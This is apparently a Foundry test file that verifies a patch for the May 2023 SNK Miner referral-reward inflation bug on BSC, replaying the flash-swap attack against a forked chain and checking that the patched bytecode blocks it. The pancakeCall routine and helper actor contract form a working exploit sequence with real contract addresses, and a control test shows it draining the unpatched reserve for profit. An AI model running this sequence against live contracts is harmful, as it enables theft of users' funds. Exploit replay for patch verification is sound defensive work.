// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the SNK Miner referral-reward inflation (May 2023, BSC).
//
// dynamicEarned(parent) paid `_getMyChildersBalanceOf(parent) * (rewardPerToken() -
// userRewardPerTokenPaid[parent]) * 45%`. The child sum was read live, so a child staked
// in the same transaction collected the parent's whole stale rate delta. The patch
// (patch/src/SNKMiner.sol) checkpoints the direct parent in bindParent, stake and exit
// before that sum changes. The runtime in patch/runtime/<address>.hex is that source
// compiled with the on-chain compiler settings; build-poc-patch.mjs writes it, and the
// Playground etches the same bytes.
//
// Run: _shared/run_poc.sh 2023-05-SNK_exp -vv

interface ISNKMiner {
    function stake(uint256 amount) external;
    function bindParent(address parent) external;
    function getReward() external;
    function exit() external;
    function dynamicEarned(address account) external view returns (uint256);
    function privateEarned(address account) external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
}

ISNKMiner constant MINER = ISNKMiner(0xA3f5ea945c4970f48E322f1e70F4CC08e70039ee);
IERC20 constant SNK = IERC20(0x05e2899179003d7c328de3C224e9dF2827406509);
IERC20 constant BUSD = IERC20(0x55d398326f99059fF775485246999027B3197955);
IPancakePair constant POOL = IPancakePair(0x7957096Bd7324357172B765C4b0996Bb164ebfd4);
IPancakeRouter constant ROUTER = IPancakeRouter(payable(0x10ED43C718714eb63d5aA57B78B54704E256024E));

string constant PATCHED_RUNTIME = "patch/runtime/0xa3f5ea945c4970f48e322f1e70f4cc08e70039ee.hex";

/// Same helper as test/SNK_exp.sol's HackerTemplate (renamed; that name is already declared).
contract SNKPatchActor {
    IERC20 constant SNK_ = IERC20(0x05e2899179003d7c328de3C224e9dF2827406509);
    ISNKMiner constant MINER_ = ISNKMiner(0xA3f5ea945c4970f48E322f1e70F4CC08e70039ee);
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "onlyOwner");
        _;
    }

    function stake() public onlyOwner {
        uint256 bal = SNK_.balanceOf(address(this));
        SNK_.approve(address(MINER_), bal);
        MINER_.stake(bal);
    }

    function bind(address p) public onlyOwner {
        MINER_.bindParent(p);
    }

    function exit1() public onlyOwner {
        MINER_.exit();
        SNK_.transfer(owner, SNK_.balanceOf(address(this)));
    }

    function exit2() public onlyOwner {
        MINER_.getReward();
        MINER_.exit();
        SNK_.transfer(owner, SNK_.balanceOf(address(this)));
    }
}

contract SNKPatchTest is Test, IPancakeCallee {
    address[] public parents;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 27_784_455);
        deal(address(SNK), address(this), 1000 ether);
        // The fork already has code at this contract's nonce-0 CREATE address.
        for (uint256 i = 0; i < 10; ++i) {
            SNKPatchActor actor = new SNKPatchActor{salt: bytes32(i + 1)}();
            SNK.transfer(address(actor), 100 ether);
            actor.stake();
            parents.push(address(actor));
        }
        SNK.approve(address(ROUTER), type(uint256).max);
        SNK.approve(address(POOL), type(uint256).max);
    }

    function _applyPatch() internal {
        vm.etch(address(MINER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _age() internal {
        vm.warp(block.timestamp + 20 days);
    }

    function _flash() internal {
        POOL.swap(80_000 ether, 0, address(this), bytes("0x123"));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        for (uint256 i = 0; i < 10; ++i) {
            SNKPatchActor child = new SNKPatchActor{salt: bytes32(i + 100)}();
            SNKPatchActor parent = SNKPatchActor(parents[i]);
            child.bind(parents[i]);
            SNK.transfer(address(child), SNK.balanceOf(address(this)));
            child.stake();
            parent.exit2();
            child.exit1();
        }
        SNK.transfer(address(POOL), 85_000 ether);
    }

    /// Control: the unpatched miner pays the inflated referral reward and the attacker
    /// keeps ~9,846 SNK after repaying the flash swap.
    function test_vulnerable_jitChildInflatesReferral() public {
        uint256 minerBefore = SNK.balanceOf(address(MINER));
        _age();
        _flash();
        uint256 snkGot = SNK.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable SNK profit", snkGot, 18);
        assertGt(snkGot, 9_000 ether, "vulnerable attack should keep thousands of SNK");
        assertGt(minerBefore - SNK.balanceOf(address(MINER)), 8_000 ether, "reserve should be drained");

        address[] memory path = new address[](2);
        path[0] = address(SNK);
        path[1] = address(BUSD);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            snkGot, 0, path, address(this), block.timestamp + 1000
        );
        emit log_named_decimal_uint("vulnerable BUSD profit", BUSD.balanceOf(address(this)), 18);
        assertGt(BUSD.balanceOf(address(this)), 20_000 ether, "vulnerable sale should clear 20,000 BUSD");
    }

    /// Same flash-stake attack against the patched miner. The repayment transfer reverts
    /// and the reward reserve is unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _age();
        uint256 minerBefore = SNK.balanceOf(address(MINER));
        uint256 snkBefore = SNK.balanceOf(address(this));
        uint256 busdBefore = BUSD.balanceOf(address(this));
        vm.expectRevert(bytes("SafeMath: subtraction overflow"));
        _flash();
        assertEq(SNK.balanceOf(address(MINER)), minerBefore, "miner reserve must be unchanged");
        assertEq(SNK.balanceOf(address(this)), snkBefore, "attacker must gain no SNK");
        assertEq(BUSD.balanceOf(address(this)), busdBefore, "attacker must gain no BUSD");
    }

    /// One attack cycle without the flash swap, so the payout can be measured: a child
    /// bound and staked with 76,000 SNK in the same block adds nothing to the parent's
    /// payout. The parent is paid exactly its private reward on its own 100 SNK.
    function test_patched_jitChildAddsNoReferralReward() public {
        _applyPatch();
        _age();
        deal(address(SNK), address(this), 76_000 ether);
        SNKPatchActor parent = SNKPatchActor(parents[0]);
        uint256 priv = MINER.privateEarned(address(parent));
        assertEq(MINER.dynamicEarned(address(parent)), 0, "parent has no children yet");

        SNKPatchActor child = new SNKPatchActor{salt: bytes32(uint256(200))}();
        child.bind(address(parent));
        SNK.transfer(address(child), 76_000 ether);
        child.stake();
        assertEq(MINER.balanceOf(address(child)), 76_000 ether, "child staked 76,000 SNK");
        assertEq(MINER.dynamicEarned(address(parent)), 0, "fresh child stake earns the parent nothing");

        uint256 minerBefore = SNK.balanceOf(address(MINER));
        parent.exit2();
        uint256 paidOut = minerBefore - SNK.balanceOf(address(MINER));
        uint256 reward = paidOut - 100 ether; // exit2 also returns the parent's 100 SNK stake
        emit log_named_decimal_uint("parent private reward (20 days, 100 SNK)", priv, 18);
        emit log_named_decimal_uint("parent paid (patched)", reward, 18);
        assertEq(reward, priv, "parent is paid only its private reward");

        child.exit1();
        assertEq(SNK.balanceOf(address(this)), 76_000 ether + 100 ether + priv, "child stake and parent funds return");
    }

    /// An honest parent earns the 45% dynamic stream on a child who was actually staked
    /// during the window, keeps it if the child then exits, and earns nothing for a child
    /// staked in the same block.
    function test_patched_dynamicRewardTracksStakeTime() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(SNK), alice, 100 ether);
        deal(address(SNK), bob, 100 ether);

        vm.startPrank(alice);
        SNK.approve(address(MINER), type(uint256).max);
        MINER.stake(100 ether);
        vm.stopPrank();

        vm.startPrank(bob);
        MINER.bindParent(alice);
        SNK.approve(address(MINER), type(uint256).max);
        MINER.stake(100 ether);
        vm.stopPrank();

        assertEq(MINER.balanceOf(alice), 100 ether, "alice staked");
        assertEq(MINER.balanceOf(bob), 100 ether, "bob staked");
        assertEq(MINER.dynamicEarned(alice), 0, "same-block child stake earns no dynamic reward");

        vm.warp(block.timestamp + 20 days);

        uint256 dyn = MINER.dynamicEarned(alice);
        uint256 priv = MINER.privateEarned(alice);
        emit log_named_decimal_uint("honest dynamic", dyn, 18);
        emit log_named_decimal_uint("honest private", priv, 18);
        assertGt(dyn, 0, "child staked for 20 days must earn a dynamic reward");
        assertGt(priv, 0, "parent must still earn a private reward");
        // Both balances were 100 SNK for the whole window: dynamic/private = 45/35.
        assertApproxEqRel(dyn * 35, priv * 45, 0.01e18, "45% dynamic vs 35% private");

        vm.prank(bob);
        MINER.exit();
        assertEq(MINER.balanceOf(bob), 0, "bob unstaked");
        assertGe(SNK.balanceOf(bob), 100 ether, "bob received his stake back");
        // exit() checkpointed alice before bob's balance dropped, so her dynamic reward remains.
        assertEq(MINER.dynamicEarned(alice), dyn, "accrued dynamic reward survives the child's exit");
        assertEq(MINER.privateEarned(alice), priv, "private reward unchanged by the child's exit");

        vm.prank(alice);
        MINER.getReward();
        assertEq(SNK.balanceOf(alice), dyn + priv, "alice is paid the accrued private and dynamic rewards");
        assertEq(MINER.dynamicEarned(alice), 0, "dynamic reward cleared");
        assertEq(MINER.privateEarned(alice), 0, "private reward cleared");
    }
}
